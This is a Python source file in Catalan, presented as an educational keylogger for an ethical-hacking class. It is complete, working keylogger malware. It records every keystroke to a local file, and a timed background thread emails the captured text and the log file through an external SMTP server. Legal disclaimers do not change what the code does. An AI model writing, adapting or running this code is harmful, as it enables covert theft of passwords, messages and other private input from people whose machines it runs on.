#!/usr/bin/env python3
"""
Keylogger Educatiu Avançat - Amb enviament per correu electrònic
ADVERTÈNCIA: Usar aquest codi en sistemes sense autorització és IL·LEGAL
Autor: Pràctica d'ASIX - Hacking Ètic
"""

from pynput import keyboard
import logging
from datetime import datetime
import os
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
import threading
import time
import json

# Configuració del fitxer de log
LOG_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_FILE = os.path.join(LOG_DIR, "keylog.txt")
CONFIG_FILE = os.path.join(LOG_DIR, "email_config.json")

# Configurar el sistema de logging
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.DEBUG,
    format='%(asctime)s - %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)

class EmailConfig:
    """Classe per gestionar la configuració del correu electrònic"""
    
    def __init__(self):
        self.config = self.load_config()
    
    def load_config(self):
        """Carrega la configuració des del fitxer JSON"""
        if os.path.exists(CONFIG_FILE):
            try:
                with open(CONFIG_FILE, 'r') as f:
                    return json.load(f)
            except Exception as e:
                print(f"[!] Error carregant configuració: {e}")
                return self.create_default_config()
        else:
            return self.create_default_config()
    
    def create_default_config(self):
        """Crea una configuració per defecte"""
        config = {
            "email_enabled": False,
            "smtp_server": "smtp.gmail.com",
            "smtp_port": 587,
            "sender_email": "el_teu_email@gmail.com",
            "sender_password": "la_teva_contrasenya_app",
            "receiver_email": "destinatari@gmail.com",
            "send_interval": 300,  # Enviar cada 5 minuts (300 segons)
            "subject": "Keylogger Report - ASIX Practice"
        }
        self.save_config(config)
        return config
    
    def save_config(self, config):
        """Guarda la configuració al fitxer JSON"""
        try:
            with open(CONFIG_FILE, 'w') as f:
                json.dump(config, f, indent=4)
            print(f"[*] Configuració guardada a: {CONFIG_FILE}")
        except Exception as e:
            print(f"[!] Error guardant configuració: {e}")
    
    def get(self, key, default=None):
        """Obté un valor de la configuració"""
        return self.config.get(key, default)

class EmailSender:
    """Classe per enviar correus electrònics amb els logs"""
    
    def __init__(self, config):
        self.config = config
        self.last_send_time = time.time()
    
    def send_email(self, log_content):
        """Envia un correu amb el contingut del log"""
        if not self.config.get("email_enabled"):
            return False
        
        try:
            # Crear el missatge
            msg = MIMEMultipart()
            msg['From'] = self.config.get("sender_email")
            msg['To'] = self.config.get("receiver_email")
            msg['Subject'] = f"{self.config.get('subject')} - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            
            # Cos del missatge
            body = f"""
Informe del Keylogger Educatiu - Pràctica d'ASIX
================================================

Data i hora: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

CONTINGUT DEL LOG:
------------------
{log_content if log_content else '[Sense dades capturades]'}

================================================
Aquest és un informe automàtic generat per a fins educatius.
            """
            
            msg.attach(MIMEText(body, 'plain'))
            
            # Adjuntar el fitxer de log si existeix
            if os.path.exists(LOG_FILE):
                try:
                    with open(LOG_FILE, 'rb') as attachment:
                        part = MIMEBase('application', 'octet-stream')
                        part.set_payload(attachment.read())
                        encoders.encode_base64(part)
                        part.add_header(
                            'Content-Disposition',
                            f'attachment; filename= keylog_{datetime.now().strftime("%Y%m%d_%H%M%S")}.txt'
                        )
                        msg.attach(part)
                except Exception as e:
                    print(f"[!] Error adjuntant fitxer: {e}")
            
            # Connectar al servidor SMTP i enviar
            server = smtplib.SMTP(self.config.get("smtp_server"), self.config.get("smtp_port"))
            server.starttls()
            server.login(self.config.get("sender_email"), self.config.get("sender_password"))
            text = msg.as_string()
            server.sendmail(
                self.config.get("sender_email"),
                self.config.get("receiver_email"),
                text
            )
            server.quit()
            
            print(f"\n[✓] Correu enviat correctament a {self.config.get('receiver_email')}")
            logging.info(f"Correu enviat a {self.config.get('receiver_email')}")
            return True
            
        except Exception as e:
            print(f"\n[!] Error enviant correu: {e}")
            logging.error(f"Error enviant correu: {e}")
            return False

class KeyLogger:
    def __init__(self, email_config):
        self.log = ""
        self.email_config = email_config
        self.email_sender = EmailSender(email_config.config)
        self.running = True
        
        print(f"[*] Keylogger iniciat - Pràctica de Ciberseguretat")
        print(f"[*] Els registres es guardaran a: {LOG_FILE}")
        
        if email_config.get("email_enabled"):
            print(f"[*] Enviament per correu ACTIVAT")
            print(f"[*] Destinatari: {email_config.get('receiver_email')}")
            print(f"[*] Interval d'enviament: {email_config.get('send_interval')} segons")
            # Iniciar el fil d'enviament automàtic
            self.email_thread = threading.Thread(target=self.auto_send_email, daemon=True)
            self.email_thread.start()
        else:
            print(f"[*] Enviament per correu DESACTIVAT")
            print(f"[*] Edita {CONFIG_FILE} per activar-lo")
        
        print(f"[*] Prem ESC per aturar el keylogger")
        logging.info("=== KEYLOGGER INICIAT ===")
    
    def auto_send_email(self):
        """Envia correus automàticament a intervals regulars"""
        interval = self.email_config.get("send_interval", 300)
        
        while self.running:
            time.sleep(interval)
            if self.running and self.log:
                print(f"\n[*] Enviant informe automàtic...")
                self.email_sender.send_email(self.log)
    
    def on_press(self, key):
        """Funció que s'executa quan es prem una tecla"""
        try:
            # Tecles normals (lletres, números, símbols)
            key_data = f"{key.char}"
            self.log += key_data
            logging.info(f"Tecla: {key.char}")
            
        except AttributeError:
            # Tecles especials (Enter, Space, Tab, etc.)
            if key == keyboard.Key.space:
                key_data = " "
                self.log += key_data
                logging.info("Tecla: [SPACE]")
            elif key == keyboard.Key.enter:
                key_data = "\n"
                self.log += key_data
                logging.info("Tecla: [ENTER]")
            elif key == keyboard.Key.tab:
                key_data = "\t"
                self.log += key_data
                logging.info("Tecla: [TAB]")
            elif key == keyboard.Key.backspace:
                self.log = self.log[:-1] if self.log else ""
                logging.info("Tecla: [BACKSPACE]")
            elif key == keyboard.Key.esc:
                # Aturar el keylogger amb ESC
                logging.info("=== KEYLOGGER ATURAT ===")
                print("\n[*] Keylogger aturat per l'usuari")
                self.running = False
                
                # Enviar informe final si està activat
                if self.email_config.get("email_enabled") and self.log:
                    print("[*] Enviant informe final...")
                    self.email_sender.send_email(self.log)
                
                return False
            else:
                key_data = f" [{str(key).replace('Key.', '').upper()}] "
                self.log += key_data
                logging.info(f"Tecla especial: {key}")
    
    def on_release(self, key):
        """Funció que s'executa quan s'allibera una tecla"""
        # Aturar el listener si es prem ESC
        if key == keyboard.Key.esc:
            return False
    
    def start(self):
        """Iniciar el keylogger"""
        with keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        ) as listener:
            listener.join()

def main():
    """Funció principal"""
    print("="*60)
    print("KEYLOGGER EDUCATIU AVANÇAT - PRÀCTICA DE CIBERSEGURETAT")
    print("="*60)
    print("\n⚠️  ADVERTÈNCIA LEGAL ⚠️")
    print("Aquest programa és només per a fins educatius.")
    print("Usar keyloggers sense autorització és IL·LEGAL.")
    print("Només usa'l al teu propi equip o en entorns de laboratori.")
    print("="*60)
    print()
    
    # Carregar configuració
    email_config = EmailConfig()
    
    # Crear instància del keylogger
    keylogger = KeyLogger(email_config)
    
    # Iniciar el keylogger
    try:
        keylogger.start()
    except KeyboardInterrupt:
        keylogger.running = False
        logging.info("=== KEYLOGGER INTERROMPUT (Ctrl+C) ===")
        print("\n[*] Keylogger interromput per l'usuari (Ctrl+C)")
        
        # Enviar informe final
        if email_config.get("email_enabled") and keylogger.log:
            print("[*] Enviant informe final...")
            keylogger.email_sender.send_email(keylogger.log)
            
    except Exception as e:
        keylogger.running = False
        logging.error(f"Error: {e}")
        print(f"\n[!] Error: {e}")
    
    print(f"\n[*] Registre guardat a: {LOG_FILE}")

if __name__ == "__main__":
    main()
